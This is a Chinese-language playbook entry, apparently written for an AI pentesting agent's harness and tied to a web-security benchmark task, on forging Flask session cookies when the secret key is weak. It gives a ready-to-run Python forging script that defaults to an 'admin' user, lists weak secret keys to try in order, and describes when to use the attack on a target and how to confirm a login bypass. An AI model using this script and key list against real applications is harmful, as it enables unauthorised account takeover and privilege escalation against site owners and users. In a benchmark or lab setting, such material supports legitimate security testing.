---
source: "harness 自建（基于 Flask/itsdangerous 公开实现，XBOW 032 实测复现）"
version: "1.1"
category: web
---

# Flask 会话伪造（弱 secret key）

检索词：flask session cookie 伪造 会话签名 itsdangerous secret key 弱密钥 admin 提权 werkzeug 登录态 302 dashboard

## 直接可用的脚本（不依赖 flask/itsdangerous）

写进 Workspace，用 `sandbox.exec` 跑：`["python3","forge.py","<secret>","<username>"]`，
输出的字符串直接放进 `Cookie: session=<值>`：

```python
import base64, hashlib, hmac, json, sys, time

def b64e(raw: bytes) -> bytes:
    return base64.urlsafe_b64encode(raw).rstrip(b"=")

def int_to_bytes(n: int) -> bytes:
    return n.to_bytes((n.bit_length() + 7) // 8 or 1, "big")

def forge(secret: str, data: dict) -> str:
    payload = b64e(json.dumps(data, separators=(",", ":")).encode())
    ts = b64e(int_to_bytes(int(time.time())))
    key = hmac.new(secret.encode(), b"cookie-session", hashlib.sha1).digest()
    body = payload + b"." + ts
    return (body + b"." + b64e(hmac.new(key, body, hashlib.sha1).digest())).decode()

print(forge(sys.argv[1], {"username": sys.argv[2] if len(sys.argv) > 2 else "admin"}))
```

**要点**：salt 必须是 `cookie-session`，密钥派生是 `HMAC-SHA1(secret, "cookie-session")`，
时间戳是 `int(time.time())` 的 4 字节大端（**不是** 2011 年纪元偏移），payload 不压缩。
用 `itsdangerous.URLSafeTimedSerializer(secret)` 直接签是**错的**（salt 默认是 `itsdangerous`）。

## 常见弱密钥（按顺序试）

```
your_secret_key   secret   secret_key   dev   development   changeme
your-secret-key   supersecret   mysecret   password   test   debug
flask-secret   key   s3cr3t   SECRET_KEY   hard to guess string
```

## 何时用

- 目标是 Flask 应用（`Server: Werkzeug/... Python/...`），登录后页面靠会话授权，
  但你不知道用户名口令；
- 响应里出现 `Set-Cookie: session=...`，登录后页面用 `session['username']` 之类判断；
- 调试器 traceback 里能看到 `session[...]`、`redirect(url_for('dashboard'))` 之类。

## 原理

Flask 的会话 cookie 不是加密的，是**用 `app.secret_key` 做 HMAC 签名**的 JSON。
密钥弱（教程默认值、源码里写死）时，可以自己造一个合法会话，直接进登录后的页面。

## 判据

- 带伪造 cookie 访问登录后的页面：**302 → /login** 说明密钥不对或字段名不对；
  **200 且页面标题/内容变成登录后页面**（例如出现 Dashboard、Logout）说明伪造成功。
- 换个密钥重试：每个密钥只要一次请求，成本很低。
